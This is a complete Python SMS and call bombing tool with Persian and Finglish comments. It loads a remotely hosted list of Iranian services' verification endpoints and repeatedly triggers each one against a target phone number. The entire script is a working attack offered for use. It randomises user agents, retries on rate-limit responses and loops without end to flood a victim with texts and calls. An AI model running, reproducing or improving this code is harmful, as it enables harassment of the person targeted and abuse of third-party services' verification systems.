#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# sms_bomber.py — نسخهٔ تک‌فایلی و مستقلِ بمباردیر پیامک/تماس
#
# اجرا روی سیستم خودت:
#   pip install aiohttp
#   python sms_bomber.py
#   python sms_bomber.py 09123456789
#   python sms_bomber.py 09123456789 hame 1 1
#   (آرگومان‌ها به‌ترتیب: shomare، halat، tekrar، regbar)
#
# لیست سرویس‌ها: اول apis.json کنار همین فایل، وگرنه از سایت پروژه دانلود می‌شود.

from __future__ import annotations

import asyncio
import json
import random
import re
import sys
import time
from urllib.parse import quote, urlencode

try:
    import aiohttp
except ImportError:
    sys.exit("avval nasb kon: pip install aiohttp")

# ============================== تنظیمات (فینگیلیش) ==============================
shomare = "09123456789"   # شماره هدف (هر فرمتی: 0912... / +98912... / 912... / 0098...)
halat = "hame"            # "sms" | "call" | "hame"
tekrar = 1                # هر سرویس چند بار در هر دور
regbar = 1                # هر بار چند درخواست هم‌زمان به هر سرویس
hamzaman = 60             # سقف درخواست هم‌زمان در کل
maks = 30                 # مکث بین دورها (ثانیه)
mohlat = 90               # بعد از موفقیت هر سرویس این مدت به آن دست نزن (ثانیه)
tool_khorooj = True       # چاپ خلاصهٔ هر دور

# ============================== ثابت‌ها ==============================
APIS_FILE = "apis.json"
APIS_SAJT = [
    "https://mrtelo.github.io/sms-tool/apis.json",
    "https://cdn.jsdelivr.net/gh/MrTelo/sms-tool@main/apis.json",
    "https://raw.githubusercontent.com/MrTelo/sms-tool/main/apis.json",
]

TIMEOUT = 12
RETRYABLE = (408, 425, 429, 500, 502, 503, 504)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:130.0) Gecko/20100101 Firefox/130.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Linux aarch64; rv:130.0) Gecko/20100101 Firefox/130.0",
    "Mozilla/5.0 (Android 14; Mobile; rv:135.0) Gecko/135.0 Firefox/135.0",
    "Mozilla/5.0 (Android 14; Mobile; rv:133.0) Gecko/133.0 Firefox/133.0",
    "Mozilla/5.0 (Android 13; Mobile; rv:131.0) Gecko/131.0 Firefox/131.0",
    "Mozilla/5.0 (Android 12; Mobile; rv:128.0) Gecko/128.0 Firefox/128.0",
    "Mozilla/5.0 (Android 15; Mobile; rv:134.0) Gecko/134.0 Firefox/134.0",
]


# ============================== شماره ==============================
def canonical(phone: str) -> str:
    """هر فرمت شماره را به +98912... تبدیل می‌کند."""
    p = re.sub(r"[\s\-()]", "", str(phone))
    if p.startswith("00"):
        p = "+" + p[2:]
    if p.startswith("+98"):
        rest = p[3:]
    elif p.startswith("98") and len(p) == 12:
        rest = p[2:]
    elif p.startswith("0") and len(p) == 11:
        rest = p[1:]
    elif len(p) == 10:
        rest = p
    else:
        raise ValueError("shomare eshtebah ast: " + str(phone))
    if not re.fullmatch(r"9\d{9}", rest):
        raise ValueError("shomare eshtebah ast: " + str(phone))
    return "+98" + rest


def fields(phone: str) -> dict:
    """همهٔ فرمت‌هایی که سرویس‌ها می‌خواهند از یک شمارهٔ واحد."""
    cc = phone[3:]
    return {"cc": cc, "intl": phone, "local": "0" + cc,
            "nop": "98" + cc, "00": "0098" + cc}


# ============================== ساخت درخواست ==============================
def render(value, f: dict, ua: str):
    if isinstance(value, str):
        for k, v in f.items():
            value = value.replace("{" + k + "}", v)
        return value.replace("{ua}", ua)
    if isinstance(value, list):
        return [render(x, f, ua) for x in value]
    if isinstance(value, dict):
        return {render(k, f, ua): render(v, f, ua) for k, v in value.items()}
    return value


def build(entry: dict, phone: str, ua: str):
    f = fields(phone)
    url = str(entry["url"])
    if "?" in url:
        base, query = url.split("?", 1)
        query = query.replace("{intl}", quote(phone, safe=""))
        url = render(base, f, ua) + "?" + render(query, f, ua)
    else:
        url = render(url, f, ua)

    headers = {
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9,fa;q=0.8",
        "User-Agent": ua,
    }
    for k, v in (entry.get("headers") or {}).items():
        headers[str(k)] = str(render(v, f, ua))

    kwargs = {}
    if entry.get("payload") is not None:
        kwargs["json"] = render(entry["payload"], f, ua)
    elif entry.get("data") is not None:
        kwargs["data"] = render(entry["data"], f, ua)
    elif entry.get("params") is not None:
        sep = "&" if "?" in url else "?"
        url += sep + urlencode(render(entry["params"], f, ua))

    method = str(entry.get("method", "POST")).upper()
    return method, url, headers, kwargs


def check_error(status: int, body) -> str | None:
    if status >= 400:
        return f"http {status}"
    if isinstance(body, dict):
        for key in ("error", "errors", "errorCode", "error_code", "errorMessage", "error_message"):
            if body.get(key):
                return f"{key}={body.get(key)}"[:120]
        for key in ("success", "ok", "accepted"):
            if body.get(key) is False:
                return f"{key}=false"
    return None


# ============================== خواندن لیست سرویس‌ها ==============================
async def load_apis(session) -> list:
    try:
        with open(APIS_FILE, encoding="utf-8") as fh:
            data = json.load(fh)
            if isinstance(data, list) and data:
                return data
    except Exception:
        pass
    for url in APIS_SAJT:
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as r:
                if r.status == 200:
                    data = await r.json(content_type=None)
                    if isinstance(data, list) and data:
                        return data
        except Exception:
            continue
    sys.exit("apis.json peyda nashod; internet ra check kon ya file ra kenar-e script bezar.")


# ============================== اجرا ==============================
async def main() -> None:
    raw = sys.argv[1] if len(sys.argv) > 1 else shomare
    if not raw:
        raw = input("shomare: ").strip()
    hal = str(sys.argv[2] if len(sys.argv) > 2 else halat).strip().lower()
    tek = max(1, int(sys.argv[3] if len(sys.argv) > 3 else tekrar))
    reg = max(1, int(sys.argv[4] if len(sys.argv) > 4 else regbar))

    if hal in ("hame", "ham", "both"):
        filter_kind = None
    elif hal in ("sms",):
        filter_kind = "sms"
    elif hal in ("call",):
        filter_kind = "call"
    else:
        sys.exit('halat bayad "sms" ya "call" ya "hame" bashad (shoma: ' + hal + ")")

    phone = canonical(raw)

    connector = aiohttp.TCPConnector(limit=int(hamzaman), limit_per_host=4, ttl_dns_cache=300)
    timeout = aiohttp.ClientTimeout(total=TIMEOUT)
    async with aiohttp.ClientSession(connector=connector, timeout=timeout,
                                     cookie_jar=aiohttp.DummyCookieJar()) as session:
        apis = await load_apis(session)

        items = []
        for i, entry in enumerate(apis):
            if not isinstance(entry, dict) or not entry.get("url"):
                continue
            if entry.get("enabled", True) is False:
                continue
            tags = [str(t).lower() for t in entry.get("tags", [])]
            kind = "call" if "call" in tags else "sms"
            if filter_kind and kind != filter_kind:
                continue
            key = re.sub(r"[^a-z0-9]+", "_", str(entry.get("name", "")).lower()).strip("_")
            items.append((key or f"api{i}", kind, entry))

        if not items:
            sys.exit("hich servisi peyda nashod.")

        print(f"shomare: {phone} | servis: {len(items)} | halat: {hal} | tekrar: {tek} | regbar: {reg}")
        print("shoroo shod... (Ctrl+C baraye stop)\n", flush=True)

        sem = asyncio.Semaphore(max(1, int(hamzaman)))
        last_ok: dict[str, float] = {}
        wave = 0

        async def hit(key: str, entry: dict) -> tuple[str, bool, str]:
            ua = random.choice(USER_AGENTS)
            method, url, headers, kwargs = build(entry, phone, ua)
            last_err = ""
            async with sem:
                for attempt in range(2):
                    try:
                        async with session.request(method, url, headers=headers, **kwargs) as resp:
                            raw_body = await resp.read()
                            status = resp.status
                            try:
                                body = json.loads(raw_body) if raw_body else None
                            except Exception:
                                body = raw_body[:300].decode("utf-8", "replace")
                            err = check_error(status, body)
                            if err is None:
                                return key, True, ""
                            last_err = err
                            if status not in RETRYABLE:
                                break
                    except Exception as exc:
                        last_err = type(exc).__name__
                    await asyncio.sleep(0.35 * (attempt + 1))
            return key, False, last_err

        while True:
            wave += 1
            now = time.monotonic()
            todo = []
            for key, kind, entry in items:
                last = last_ok.get(key)
                if last is None or (now - last) >= mohlat:
                    todo.append((key, entry))

            tasks = [hit(key, entry)
                     for key, entry in todo
                     for _ in range(tek * reg)]
            results = await asyncio.gather(*tasks)

            ok_names = []
            for key, good, _err in results:
                if good:
                    last_ok[key] = time.monotonic()
                    if key not in ok_names:
                        ok_names.append(key)

            if tool_khorooj:
                print(f"dore {wave}: {len(results)} darkhast | movafagh {sum(1 for r in results if r[1])} | servis-haye movafagh: {len(ok_names)}", flush=True)
                if ok_names:
                    print("  " + ", ".join(ok_names[:15]), flush=True)

            await asyncio.sleep(max(0.0, float(maks)))


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nbomb kardan tavasot-e shoma stop shod.")
